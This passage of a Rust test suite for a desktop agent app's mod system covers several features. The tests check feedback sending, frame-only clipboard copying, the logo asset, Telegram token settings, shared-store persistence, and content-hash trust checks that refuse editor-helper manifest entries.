        assert!(direct["body"].get("log").is_none() && direct["hasLog"] == false, "{direct}");
        assert!(direct["note"].as_str().unwrap().contains("The log lines are left out"), "{direct}");
        for other in ["feedback", "frame-settings", "my-mod/frame-feedback"] {
            assert_eq!(preview(other, "words"), json!({ "body": draft }), "{other}: no id, no log, no note");
            assert!(send(other, &direct["body"]).is_err(), "{other}");
        }
        assert!(!app_dir().join("reports").exists(), "nothing was sent");
        // Refused: the reason, and nothing kept.
        assert_eq!(send("frame-feedback", &preview("frame-feedback", "")["body"]), Ok(HostValue::Str("Write a message first.".into())));
        assert!(!app_dir().join("reports").exists());
        // Taken by no server: the number, and that it waits.
        let done = from_host(&send("frame-feedback", &direct["body"]).unwrap());
        assert!(done["sent"] == false && done["number"].as_str().unwrap().starts_with("HX-"), "{done}");
        assert_eq!(std::fs::read_dir(app_dir().join("reports")).unwrap().count(), 1);
    }

    #[test]
    fn copy_text_is_for_settings_and_feedback_frames_and_refuses_more_than_4096_bytes() {
        std::thread::spawn(|| {
            use gpui_shell::HostArguments;
            let text = |s: &str| HostArguments::new([HostValue::Str(s.into())]);
            for name in ["", "test", "settings", "feedback", "frame-feedback-x", "frame-settings-x", "Frame-Settings", "frame-settings ", "my-mod/frame-settings"] {
                let host = module(Instance { name: name.into(), props: Value::Null }, 1);
                let err = host.call("copyText", &text("/pair 123456")).expect_err(name);
                assert_eq!(err.message(), "copying is frame-only", "{name:?}");
                assert!(host.call("copyText", &HostArguments::default()).is_err(), "{name:?}");
            }
            // The report's number has a Copy button.
            let feedback = module(Instance { name: "frame-feedback".into(), props: Value::Null }, 3);
            assert_eq!(feedback.call("copyText", &text("HX-7K2M")), Ok(HostValue::Str("no window to copy from".into())));
            let host = module(Instance { name: "frame-settings".into(), props: Value::Null }, 2);
            let too_long = Ok(HostValue::Str("that is too long to copy".into()));
            // No app runs here: text that passes the checks reaches the clipboard step, which has no window.
            // So an empty string is allowed (it is not refused as too long or as no text).
            let reached = Ok(HostValue::Str("no window to copy from".into()));
            for (label, s, want) in [
                ("empty", String::new(), &reached),
                ("4096 bytes", "x".repeat(4096), &reached),
                ("4097 bytes", "x".repeat(4097), &too_long),
                ("2048 two-byte characters, 4096 bytes", "\u{e9}".repeat(2048), &reached),
                ("2049 two-byte characters, 4098 bytes", "\u{e9}".repeat(2049), &too_long),
                ("1366 three-byte characters, 4098 bytes", "\u{20ac}".repeat(1366), &too_long),
                ("a windows path", r"C:\Users\Ana López\AppData\Roaming\h0x-ade\telegram-token.tmp".to_owned(), &reached),
                ("the pair command", "/pair 123456".to_owned(), &reached),
                ("a NUL and newlines", "a\0b\r\nc".to_owned(), &reached),
            ] {
                assert_eq!(&host.call("copyText", &text(&s)), want, "{label}");
            }
            let objects = HostValue::Object(vec![("text".into(), HostValue::Str("x".into()))]);
            let arrays = HostValue::Array(vec![HostValue::Str("x".into())]);
            for arg in [HostValue::Null, HostValue::Bool(true), HostValue::Number(1.0), arrays, objects] {
                assert!(host.call("copyText", &HostArguments::new([arg.clone()])).is_err(), "{arg:?} is not a string");
            }
            assert!(host.call("copyText", &HostArguments::default()).is_err(), "no argument");
        })
        .join()
        .unwrap();
    }

    #[test]
    fn the_sidebar_logo_is_an_embedded_one_path_svg_mark_and_the_frame_keeps_the_png() {
        let file = |files: &'static [(&'static str, &'static [u8])], path: &str| -> &'static [u8] {
            files.iter().find(|(p, _)| *p == path).map(|(_, b)| *b).unwrap_or_else(|| panic!("{path} is not embedded"))
        };
        let mark = file(DEFAULT_MODS, "workspace-chrome/hyperox-mark.svg");
        assert!(!mark.is_empty() && mark.len() < 8 * 1024, "a small mark: {} bytes", mark.len());
        let mark = std::str::from_utf8(mark).unwrap();
        assert!(mark.trim_start().starts_with("<svg") && mark.contains("viewBox=\""), "{mark}");
        assert_eq!(mark.matches("<path").count(), 1, "a single path: {mark}");
        assert!(mark.contains("fill=\"currentColor\""), "coloured by the text colour: {mark}");
        for other in ["<image", "<style", "<script", "href=", "data:"] {
            assert!(!mark.contains(other), "no {other} in the mark: {mark}");
        }
        assert!(DEFAULT_MODS.iter().all(|(p, _)| !p.ends_with("hyperox-white.png")), "the white PNG is gone");
        // What's new keeps the PNG; the welcome header and the Info tile use the theme-aware mark
        // (VQA-POLISH-1 D6: the PNG was unreadable in one theme).
        let png = file(FRAME_MODS, "welcome/hyperox.png");
        assert_eq!(&png[..8], b"\x89PNG\r\n\x1a\n", "a PNG");
        let whatsnew = std::str::from_utf8(file(FRAME_MODS, "whatsnew/main.js")).unwrap();
        assert!(whatsnew.contains("image(\"frame/welcome/hyperox.png\")"), "{whatsnew}");
        for page in ["welcome/main.js", "settings/main.js"] {
            let page = std::str::from_utf8(file(FRAME_MODS, page)).unwrap();
            assert!(page.contains("svg(\"mods/workspace-chrome/hyperox-mark.svg\")"), "{page}");
            assert!(!page.contains("image(\"frame/welcome/hyperox.png\")"), "{page}");
        }
        // The chrome mod names exactly the path the app installs it under, and no PNG logo.
        let chrome = std::str::from_utf8(file(DEFAULT_MODS, "workspace-chrome/main.js")).unwrap();
        assert!(chrome.contains("svg(\"mods/workspace-chrome/hyperox-mark.svg\")"), "{chrome}");
        assert!(!chrome.contains("hyperox.png") && !chrome.contains("hyperox-white.png"), "{chrome}");
    }

    #[test]
    fn the_telegram_token_box_saves_on_enter_and_waits_for_the_token_shape_on_a_pause() {
        // The render tests act out these handlers; this keeps them wired as acted out.
        let page = include_str!("../defaults/frame/settings/main.js");
        assert!(page.contains(r#"const TOKEN_SHAPE = /^\d+:[A-Za-z0-9_-]{20,}$/;"#), "the core's token rule");
        assert!(page.contains(r#"this.tokenInput.on("submit", (_e, cx) => this.saveToken(cx, true));"#));
        assert!(page.contains(r#"this.tokenInput.on("change", (_e, cx) => { this.tokenAt = Date.now();"#));
        assert!(page.contains("this.tokenInput.set_masked(true);"), "the token is masked");
        let flat = page.split_whitespace().collect::<Vec<_>>().join(" ");
        assert!(flat.contains("this.checkAt = Date.now(); this.tokenAt = 0;"), "Enter during a check keeps the newer token waiting");
        assert!(flat.contains("const token = this.tokenInput.value().trim(); if (TOKEN_SHAPE.test(token)) { this.tokenAt = 0; this.saveToken(cx); }"), "the pause saves only the shape");
        assert!(!page.contains("\"st-r-token\""), "no Save button");
        assert!(page.contains("copyText(command)") && page.contains("const command = this.pairing ? `/pair ${this.pairing.code}` : \"\";"));
    }

    #[test]
    fn keyboard_focus_is_opt_in_and_commands_only_reach_the_shown_copy() {
        for metadata in [json!({}), json!({"focusable": false})] {
            assert!(!serde_json::from_value::<Hint>(metadata).unwrap().focusable);
        }
        assert!(serde_json::from_value::<Hint>(json!({"focusable": true})).unwrap().focusable);

        let (first_tx, first) = async_channel::unbounded();
        let (second_tx, second) = async_channel::unbounded();
        let (hidden_tx, hidden) = async_channel::unbounded();
        COMMANDS.with_borrow_mut(|c| *c = vec![
            (1, "same-mod".into(), first_tx),
            (2, "same-mod".into(), second_tx),
            (3, "same-mod".into(), hidden_tx),
        ]);
        set_shown_copies([1, 2].into());
        assert!(send_command_to(2, "focus"));
        assert_eq!(second.try_recv().unwrap(), "focus");
        assert!(first.is_empty());
        assert!(hidden.is_empty());
        assert!(!send_command_to(3, "focus"));
        assert!(!send_command_to(99, "focus"));
        // Existing mod key bindings still broadcast to every shown copy.
        assert!(send_command("same-mod", "existing-key"));
        assert_eq!(first.try_recv().unwrap(), "existing-key");
        assert_eq!(second.try_recv().unwrap(), "existing-key");
        assert!(hidden.is_empty());
        COMMANDS.with_borrow_mut(Vec::clear);
        set_shown_copies(Default::default());
    }

    #[cfg(unix)]
    #[test]
    fn known_agents_uses_snapshot_and_refreshes_changed_commands() {
        let snapshot = vec![json!({"key": "claude", "run": ["h0x_issue57_not_installed"]})];
        let first = std::thread::spawn(move || known_agents(None, snapshot)).join().unwrap().unwrap();
        assert_eq!(first[0]["run"], json!(["h0x_issue57_not_installed"]));
        assert_eq!(first[0]["installed"], false);
        let snapshot = vec![json!({"key": "claude", "run": ["printf"]}), json!({"key": "claude-alt", "run": ["printf"]})];
        let next = std::thread::spawn(move || known_agents(None, snapshot)).join().unwrap().unwrap();
        assert_eq!(next.as_array().unwrap().len(), 2);
        assert_eq!(next[0]["installed"], true);
        assert_eq!(next[1]["key"], "claude-alt");
        assert_eq!(next[1]["installed"], true);
    }

    #[test]
    fn a_check_for_agents_that_failed_is_an_error_and_is_asked_again() {
        const NAME: &str = "mods::tests::a_check_for_agents_that_failed_is_an_error_and_is_asked_again";
        const CHILD: &str = "H0X_ADE_TEST_FAILED_AGENT_CHECK";
        if std::env::var_os(CHILD).is_none() {
            // No program is found in its PATH, so no core of this computer is asked.
            let empty = std::env::temp_dir().join(format!("h0x-mods-agent-check-{}", std::process::id()));
            std::fs::create_dir_all(&empty).unwrap();
            let out = std::process::Command::new(std::env::current_exe().unwrap())
                .args(["--exact", NAME, "--nocapture"])
                .env(CHILD, "1").env("PATH", &empty).env("H0X_ADE_HOME", &empty)
                .output().unwrap();
            let _ = std::fs::remove_dir_all(&empty);
            let log = format!("{}{}", String::from_utf8_lossy(&out.stdout), String::from_utf8_lossy(&out.stderr));
            assert!(out.status.success() && log.contains("1 passed"), "{log}");
            return;
        }
        crate::core_bin::use_core(app_dir().join("no-core-here"));
        let list = || vec![json!({"key": "one", "run": ["one"]}), json!({"key": "two", "run": ["two"]})];
        let far = Some("far".to_owned());
        let remembered = || SEEN.lock().unwrap().as_ref().is_some_and(|s| s.contains_key(&Some("far".to_owned())));
        for _ in 0..2 {
            assert!(known_agents(far.clone(), list()).is_err());
            assert!(agent_installed(far.clone(), list(), "one").is_err(), "not known is not \"not installed\"");
            assert!(!remembered());
        }
        // What an answer said stays for a minute; a change in the list asks again.
        SEEN.lock().unwrap().get_or_insert_with(Default::default).insert(far.clone(), (std::time::Instant::now(), vec!["one".into(), "two".into()], vec!["two".into()]));
        assert_eq!(agent_installed(far.clone(), list(), "two"), Ok(true));
        assert_eq!(agent_installed(far.clone(), list(), "one"), Ok(false));
        assert_eq!(agent_installed(far.clone(), list(), "no such key"), Ok(false));
        assert!(known_agents(far.clone(), list()[..1].to_vec()).is_err());
        assert_eq!(known_agents(far, vec![]), Ok(json!([])), "nothing to look for");
    }

    #[test]
    fn shared_bursts_persist_only_complete_snapshots_and_finish_at_final_state() {
        let root = if cfg!(target_os = "linux") { PathBuf::from("/var/tmp") } else { std::env::temp_dir() };
        let dir = root.join(format!("h0x-shared-stress-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("shared.json");
        let reading = std::sync::Arc::new(std::sync::atomic::AtomicBool::new(true));
        let reader = {
            let path = path.clone();
            let reading = reading.clone();
            std::thread::spawn(move || {
                while reading.load(std::sync::atomic::Ordering::Relaxed) {
                    match std::fs::read(&path) {
                        Ok(bytes) => { serde_json::from_slice::<Value>(&bytes).unwrap(); }
                        // Windows refuses to open a file while a rename replaces it. The reader
                        // got no bytes, so that is not a torn snapshot.
                        Err(e) if cfg!(windows) && e.kind() == std::io::ErrorKind::PermissionDenied => {}
                        Err(e) => assert_eq!(e.kind(), std::io::ErrorKind::NotFound),
                    }
                    std::thread::yield_now();
                }
            })
        };
        let expected = std::thread::spawn(move || {
            SHARED.with_borrow_mut(|s| *s = Some(SharedStore::load(path)));
            for i in 0..2000 {
                set_shared("changing".into(), json!("x".repeat(if i % 2 == 0 { 16000 } else { 3 })));
                set_shared("revision".into(), json!(i));
            }
            set_shared("final".into(), json!(true));
            finish_shared();
            with_shared(|s| s.values.clone())
        }).join().unwrap();
        reading.store(false, std::sync::atomic::Ordering::Relaxed);
        reader.join().unwrap();
        let actual: serde_json::Map<String, Value> = serde_json::from_slice(&std::fs::read(dir.join("shared.json")).unwrap()).unwrap();
        assert_eq!(actual, expected);
        assert_eq!(std::fs::read_dir(&dir).unwrap().count(), 1);
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn corrupt_shared_file_is_kept_before_starting_empty() {
        let root = if cfg!(target_os = "linux") { PathBuf::from("/var/tmp") } else { std::env::temp_dir() };
        let dir = root.join(format!("h0x-shared-corrupt-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("shared.json");
        let corrupt = b"{\"kept\":true} old snapshot tail";
        std::fs::write(&path, corrupt).unwrap();
        let store = SharedStore::load(path.clone());
        assert!(store.values.is_empty());
        assert!(store.writable);
        assert!(!path.exists());
        let backup = std::fs::read_dir(&dir).unwrap().next().unwrap().unwrap().path();
        assert!(backup.file_name().unwrap().to_string_lossy().starts_with("shared.json.corrupt-"));
        assert_eq!(std::fs::read(&backup).unwrap(), corrupt);
        crate::persist::write_atomic(&path, "{}").unwrap();
        assert_eq!(std::fs::read(backup).unwrap(), corrupt);
        std::fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn navigation_follows_mod_order() {
        let available = || vec!["t1".into(), "t2".into(), "t3".into()];
        AGENT_ORDER.with(|s| s.borrow_mut().clear());
        assert_eq!(agent_order(available()), available());
        AGENT_ORDER.with(|s| *s.borrow_mut() = vec!["t3".into(), "gone".into(), "t1".into(), "t3".into()]);
        assert_eq!(agent_order(available()), vec!["t3", "t1", "t2"]);
        assert!(agent_order(Vec::new()).is_empty());
        AGENT_ORDER.with(|s| *s.borrow_mut() = vec!["t2".into(), "t1".into(), "t3".into()]);
        assert_eq!(agent_order(available()), vec!["t2", "t1", "t3"]);
        AGENT_ORDER.with(|s| s.borrow_mut().clear());
    }

    #[test]
    fn an_added_file_makes_a_shipped_mod_edited() {
        let dir = std::env::temp_dir().join(format!("h0x-ade-shipped-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("icons")).unwrap();
        std::fs::write(dir.join("main.js"), "a").unwrap();
        std::fs::write(dir.join("icons/x.svg"), "b").unwrap();
        let files: Files = [("main.js".to_owned(), fingerprint(b"a")), ("icons/x.svg".to_owned(), fingerprint(b"b"))].into();
        assert!(as_shipped(&dir, &files));
        std::fs::write(dir.join("gpui-kit.d.ts"), "generated").unwrap();
        std::fs::write(dir.join("jsconfig.json"), "generated").unwrap();
        assert!(as_shipped(&dir, &files));
        std::fs::write(dir.join(".DS_Store"), "finder").unwrap();
        std::fs::create_dir(dir.join(".vscode")).unwrap();
        std::fs::write(dir.join(".vscode/settings.json"), "{}").unwrap();
        assert!(!as_shipped(&dir, &files));
        std::fs::write(dir.join("mine.js"), "c").unwrap();
        assert!(!as_shipped(&dir, &files));
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn only_finder_files_and_the_two_editor_helpers_are_not_an_edit() {
        let dir = std::env::temp_dir().join(format!("h0x-ade-dots-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("icons")).unwrap();
        std::fs::write(dir.join("main.js"), "a").unwrap();
        std::fs::write(dir.join("icons/x.svg"), "b").unwrap();
        let files: Files = [("main.js".to_owned(), fingerprint(b"a")), ("icons/x.svg".to_owned(), fingerprint(b"b"))].into();
        for (added, shipped) in [
            (".DS_Store", true),
            ("icons/.DS_Store", true),
            ("gpui-kit.d.ts", true),
            ("jsconfig.json", true),
            (".env", false),
            (".git/HEAD", false),
            (".cache/a/b.txt", false),
            ("icons/.hidden.svg", false),
            ("icons/jsconfig.json", false),
            (".DS_Store/mine.txt", false),
            (".DS_Store.txt", false),
            ("my notes/é.md", false),
        ] {
            let path = dir.join(added);
            std::fs::create_dir_all(path.parent().unwrap()).unwrap();
            std::fs::write(&path, "").unwrap();
            assert_eq!(as_shipped(&dir, &files), shipped, "{added}");
            std::fs::remove_file(&path).unwrap();
            if added == ".DS_Store/mine.txt" { std::fs::remove_dir(path.parent().unwrap()).unwrap(); }
            assert!(as_shipped(&dir, &files), "without {added}");
        }
        std::fs::remove_file(dir.join("icons/x.svg")).unwrap();
        assert!(!as_shipped(&dir, &files), "one deleted");
        std::fs::remove_dir_all(&dir).unwrap();
    }

    #[test]
    fn an_update_keeps_a_mod_folder_with_a_persons_dot_files() {
        let root = std::env::temp_dir().join(format!("h0x-ade-sync-dots-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let (mods, record) = (root.join("mods"), root.join("installed.json"));
        let read = |p: &str| std::fs::read_to_string(mods.join(p)).unwrap_or_default();
        let v1: &[(&str, &[u8])] = &[("a/main.js", b"a1"), ("b/main.js", b"b1"), ("gone/main.js", b"g1"), ("left/main.js", b"l1")];
        sync_defaults(&mods, &record, v1).unwrap();
        for (path, text) in [("a/.env", "mine"), ("b/.DS_Store", "finder"), ("gone/.git/config", "mine too"), ("left/.DS_Store", "finder")] {
            std::fs::create_dir_all(mods.join(path).parent().unwrap()).unwrap();
            std::fs::write(mods.join(path), text).unwrap();
        }
        let v2: &[(&str, &[u8])] = &[("a/main.js", b"a2"), ("b/main.js", b"b2")];
        sync_defaults(&mods, &record, v2).unwrap();
        assert_eq!((read("a/main.js"), read("b/main.js")), ("a2".into(), "b2".into()));
        assert_eq!((read("a-edited/main.js"), read("a-edited/.env")), ("a1".into(), "mine".into()));
        assert!(!mods.join("b-edited").exists());
        assert_eq!((read("gone/main.js"), read("gone/.git/config")), ("g1".into(), "mine too".into()));
        assert!(!mods.join("left").exists());
        // The same version again: a dot file is kept too.
        std::fs::write(mods.join("b/.note"), "later").unwrap();
        sync_defaults(&mods, &record, v2).unwrap();
        assert_eq!(read("b-edited/.note"), "later");
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn a_mod_folder_over_the_walk_limit_is_kept_by_an_update() {
        let root = std::env::temp_dir().join(format!("h0x-ade-sync-limit-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let (mods, record) = (root.join("mods"), root.join("installed.json"));
        sync_defaults(&mods, &record, &[("a/main.js", b"a1")]).unwrap();
        // Only its length counts: nothing is written. The walk stops before it, with `main.js` alone found.
        let big = "zz.bin";
        std::fs::File::create(mods.join("a").join(big)).unwrap().set_len(MAX_BYTES + 1).unwrap();
        assert!(walk_mod(&mods.join("a"), true).1);
        sync_defaults(&mods, &record, &[("a/main.js", b"a2")]).unwrap();
        assert_eq!(std::fs::metadata(mods.join("a-edited").join(big)).unwrap().len(), MAX_BYTES + 1);
        assert_eq!(std::fs::read_to_string(mods.join("a/main.js")).unwrap(), "a2");
        std::fs::remove_dir_all(&root).unwrap();
    }

    /// macOS refuses such a name.
    #[cfg(any(windows, target_os = "linux"))]
    #[test]
    fn an_added_file_whose_name_is_not_text_is_an_edit() {
        #[cfg(windows)]
        let name: std::ffi::OsString = std::os::windows::ffi::OsStringExt::from_wide(&[0x6d, 0xd800, 0x65]);
        #[cfg(target_os = "linux")]
        let name: std::ffi::OsString = std::os::unix::ffi::OsStringExt::from_vec(vec![0x6d, 0xff, 0x65]);
        let dir = std::env::temp_dir().join(format!("h0x-ade-odd-name-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("main.js"), "a").unwrap();
        let files: Files = [("main.js".to_owned(), fingerprint(b"a"))].into();
        std::fs::write(dir.join(&name), "mine").unwrap();
        let shipped = as_shipped(&dir, &files);
        std::fs::remove_dir_all(&dir).unwrap();
        assert!(!shipped);
    }

    /// Built-in (ADR-048) is the shipped bytes, not the name or the folder.
    #[test]
    fn only_byte_identical_shipped_mods_are_built_in() {
        let root = std::env::temp_dir().join(format!("h0x-ade-builtin-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let shipped: &[(&str, &[u8])] = &[("tool/main.js", b"export default 1;\n"), ("tool/icons/x.svg", b"<svg/>"), ("other/main.js", b"x")];
        let dir = root.join("tool");
        std::fs::create_dir_all(dir.join("icons")).unwrap();
        std::fs::write(dir.join("main.js"), b"export default 1;\n").unwrap();
        std::fs::write(dir.join("icons/x.svg"), b"<svg/>").unwrap();
        assert!(is_shipped(&dir, shipped));
        // The editor helpers gpui-shell writes on load don't count.
        std::fs::write(dir.join("gpui-kit.d.ts"), "generated").unwrap();
        std::fs::write(dir.join("jsconfig.json"), "generated").unwrap();
        assert!(is_shipped(&dir, shipped));
        // One byte changed: not built-in.
        std::fs::write(dir.join("main.js"), b"export default 2;\n").unwrap();
        assert!(!is_shipped(&dir, shipped));
        std::fs::write(dir.join("main.js"), b"export default 1;\n").unwrap();
        // A file missing or added: not built-in.
        std::fs::remove_file(dir.join("icons/x.svg")).unwrap();
        assert!(!is_shipped(&dir, shipped));
        std::fs::write(dir.join("icons/x.svg"), b"<svg/>").unwrap();
        std::fs::write(dir.join("extra.js"), b"").unwrap();
        assert!(!is_shipped(&dir, shipped));
        std::fs::remove_file(dir.join("extra.js")).unwrap();
        assert!(is_shipped(&dir, shipped));
        // Same code under a name HyperOx doesn't ship, or nothing shipped at all.
        let copy = root.join("tool-copy");
        std::fs::create_dir_all(copy.join("icons")).unwrap();
        std::fs::write(copy.join("main.js"), b"export default 1;\n").unwrap();
        std::fs::write(copy.join("icons/x.svg"), b"<svg/>").unwrap();
        assert!(!is_shipped(&copy, shipped));
        assert!(!is_shipped(&dir, &[]));
        // An empty folder of a shipped name.
        std::fs::create_dir_all(root.join("other")).unwrap();
        assert!(!is_shipped(&root.join("other"), shipped));
        std::fs::remove_dir_all(&root).unwrap();
        // Every shipped mod, written out as shipped, is built-in.
        let staged = std::env::temp_dir().join(format!("h0x-ade-builtin-all-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&staged);
        for (folder, files) in [("mods", DEFAULT_MODS), ("frame", FRAME_MODS)] {
            for (path, bytes) in files {
                let file = staged.join(folder).join(path);
                std::fs::create_dir_all(file.parent().unwrap()).unwrap();
                std::fs::write(file, bytes).unwrap();
            }
            for name in files.iter().filter_map(|(p, _)| p.split('/').next()).collect::<std::collections::BTreeSet<_>>() {
                assert!(is_shipped(&staged.join(folder).join(name), files), "{folder}/{name}");
            }
        }
        std::fs::remove_dir_all(&staged).unwrap();
    }

    #[test]
    fn a_dot_file_counts_in_a_shipped_mod_and_only_finders_own_file_does_not() {
        let root = std::env::temp_dir().join(format!("h0x-ade-builtin-dots-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let shipped: &[(&str, &[u8])] = &[("tool/main.js", b"export default 1;\n"), ("tool/icons/x.svg", b"<svg/>")];
        let dir = root.join("tool");
        std::fs::create_dir_all(dir.join("icons/deep")).unwrap();
        std::fs::write(dir.join("main.js"), b"export default 1;\n").unwrap();
        std::fs::write(dir.join("icons/x.svg"), b"<svg/>").unwrap();
        // One at a time: some disks do not tell `.ds_store` from `.DS_Store`.
        for file in [".hidden.js", ".env", "icons/.x.svg", ".git/config", ".ds_store", "x.DS_Store", ".DS_Store.js", ".DS_Store/main.js", "icons/.DS_Store/x"] {
            let path = dir.join(file);
            let folder = path.parent().unwrap();
            let made = !folder.exists();
            std::fs::create_dir_all(folder).unwrap();
            std::fs::write(&path, "").unwrap();
            assert!(!is_shipped(&dir, shipped), "{file}");
            std::fs::remove_file(&path).unwrap();
            if made {
                std::fs::remove_dir(folder).unwrap();
            }
            assert!(is_shipped(&dir, shipped), "without {file}");
        }
        for file in [".DS_Store", "icons/.DS_Store", "icons/deep/.DS_Store"] {
            std::fs::write(dir.join(file), "finder").unwrap();
            assert!(is_shipped(&dir, shipped), "{file}");
        }
        // It stands in for no file of the mod.
        std::fs::remove_file(dir.join("icons/x.svg")).unwrap();
        assert!(!is_shipped(&dir, shipped));
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn an_edit_that_keeps_size_and_modified_time_still_asks_again() {
        // Shared mod code is keyed by content, like the consent: a same-size edit with the old
        // modified time (what a tool that restores times does) must not pass as the consented file.
        let root = std::env::temp_dir().join(format!("h0x-ade-samesize-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("main.js"), "export default 1;").unwrap();
        let before = std::fs::metadata(root.join("main.js")).unwrap().modified().unwrap();
        let found = Found { id: "x".into(), dir: root.clone(), hint: Hint::default(), stamp: SystemTime::now() };
        let hash = content_hash(&root);
        let allowed: BTreeMap<String, crate::settings::ModChoice> = [("x".to_owned(), crate::settings::ModChoice { hash: hash.clone(), allow: true })].into();
        assert_eq!(trust(&found, &allowed), Trust::Allowed);
        std::fs::write(root.join("main.js"), "export default 2;").unwrap();
        let file = std::fs::File::options().write(true).open(root.join("main.js")).unwrap();
        file.set_modified(before).unwrap();
        drop(file);
        assert_eq!(std::fs::metadata(root.join("main.js")).unwrap().modified().unwrap(), before);
        assert_eq!(trust(&found, &allowed), Trust::Ask(content_hash(&root)));
        assert_ne!(content_hash(&root), hash);
        std::fs::remove_dir_all(&root).unwrap();
    }

    #[test]
    fn the_hash_covers_files_at_any_depth_and_through_links_and_refuses_a_helper_entry() {
        let root = std::env::temp_dir().join(format!("h0x-ade-deep-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        let mut deep = root.clone();
        for i in 0..17 {
            deep.push(format!("d{i}"));
        }
        std::fs::create_dir_all(&deep).unwrap();
        std::fs::write(root.join("main.js"), "a").unwrap();
        std::fs::write(deep.join("x.js"), "1").unwrap();
        let hash = content_hash(&root);
        std::fs::write(deep.join("x.js"), "2").unwrap();
        assert_ne!(content_hash(&root), hash, "a 17-level-deep file is hashed");
        std::fs::remove_dir_all(&root).unwrap();

        // A manifest whose entry is an editor helper (any spelling) is refused.
        std::fs::create_dir_all(&root).unwrap();
        std::fs::write(root.join("main.js"), "a").unwrap();
        let found = Found { id: "x".into(), dir: root.clone(), hint: Hint::default(), stamp: SystemTime::now() };
        let allowed = |h: String| -> BTreeMap<String, crate::settings::ModChoice> { [("x".to_owned(), crate::settings::ModChoice { hash: h, allow: true })].into() };
        for entry in ["jsconfig.json", "./jsconfig.json", "lib/../JSConfig.json", "sub\\..\\gpui-kit.d.ts"] {
            std::fs::write(root.join("gpui-shell.json"), format!(r#"{{"id":"x","name":"x","entry":{}}}"#, serde_json::to_string(entry).unwrap())).unwrap();
            assert!(entry_is_helper(&root), "{entry}");
            assert_eq!(trust(&found, &allowed(content_hash(&root))), Trust::Denied, "{entry}");
        }
        std::fs::write(root.join("gpui-shell.json"), r#"{"id":"x","name":"x","entry":"lib/jsconfig.json"}"#).unwrap();
        assert!(!entry_is_helper(&root));
        std::fs::write(root.join("gpui-shell.json"), r#"{"id":"x","name":"x","entry":"main.js"}"#).unwrap();
        assert_eq!(trust(&found, &allowed(content_hash(&root))), Trust::Allowed);

        // A file reachable only through a folder link (symlink or junction) is hashed too.
        let outside = std::env::temp_dir().join(format!("h0x-ade-outside-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&outside);
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(outside.join("far.js"), "1").unwrap();
        let link = root.join("linked");
        #[cfg(unix)]
        let made = std::os::unix::fs::symlink(&outside, &link).is_ok();
        #[cfg(windows)]
        let made = std::process::Command::new("cmd").args(["/C", "mklink", "/J"]).arg(&link).arg(&outside).output().is_ok_and(|o| o.status.success());
        if made {
            let hash = content_hash(&root);
            assert!(mod_files(&root, true).contains(&"linked/far.js".to_owned()));
            std::fs::write(outside.join("far.js"), "2").unwrap();
            assert_ne!(content_hash(&root), hash);
            // A link back up is a loop: it ends, and the hash still comes out.
            #[cfg(unix)]
            std::os::unix::fs::symlink(&root, outside.join("up")).unwrap();
            assert_eq!(content_hash(&root).len(), 64);
        }
        let _ = std::fs::remove_dir_all(&outside);
        let _ = std::fs::remove_dir_all(&root);
    }

    /// A folder link at `link` to `target`: a symlink, or a junction on Windows (no privilege needed).
    fn link_folder(target: &Path, link: &Path) {
        #[cfg(unix)]
        std::os::unix::fs::symlink(target, link).unwrap();
        #[cfg(windows)]
        assert!(std::process::Command::new("cmd").args(["/C", "mklink", "/J"]).arg(link).arg(target).output().unwrap().status.success(), "junction {}", link.display());
    }

    #[test]
    fn a_helper_entry_is_refused_however_it_is_spelled_and_nothing_else_is() {
        let root = std::env::temp_dir().join(format!("h0x-ade-entry-spellings-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&root);
        std::fs::create_dir_all(root.join("lib")).unwrap();
        std::fs::write(root.join("main.js"), "export default 1;\n").unwrap();
        let manifest = |entry: Value| std::fs::write(root.join("gpui-shell.json"), json!({"id": "x", "name": "x", "entry": entry}).to_string()).unwrap();
        for entry in ["jsconfig.json/", ".//jsconfig.json", "./sub/.././jsconfig.json", "a/b/../../GPUI-KIT.D.TS", "a\\b\\..\\..\\Gpui-Kit.d.ts", "../jsconfig.json"] {
            manifest(json!(entry));
            assert!(entry_is_helper(&root), "{entry:?}");
        }
        // Not a helper: empty, the root itself, a folder, other names, nested helpers (they are hashed),
        // and percent escapes (no one decodes them).
        for entry in ["", ".", "./", "lib", "main.js", "jsconfig", "jsconfig.json.js", "gpui-kit.d.ts.bak", "lib/gpui-kit.d.ts", "lib\\jsconfig.json", "%2e%2e/jsconfig.json", "jsconfig%2ejson"] {
            manifest(json!(entry));
            assert!(!entry_is_helper(&root), "{entry:?}");
        }
        // An entry that is not a string, a missing entry, a broken manifest, or no manifest: nothing to refuse here.
        for entry in [json!(null), json!(42), json!(["jsconfig.json"]), json!({"path": "jsconfig.json"})] {
            manifest(entry.clone());
            assert!(!entry_is_helper(&root), "{entry}");
        }
        std::fs::write(root.join("gpui-shell.json"), r#"{"id":"x","name":"x"}"#).unwrap();
        assert!(!entry_is_helper(&root));
        std::fs::write(root.join("gpui-shell.json"), r#"{"id":"x","entry":"jsconfig.json""#).unwrap();
        assert!(!entry_is_helper(&root));
        std::fs::write(root.join("gpui-shell.json"), "").unwrap();
        assert!(!entry_is_helper(&root));
        std::fs::remove_file(root.join("gpui-shell.json")).unwrap();
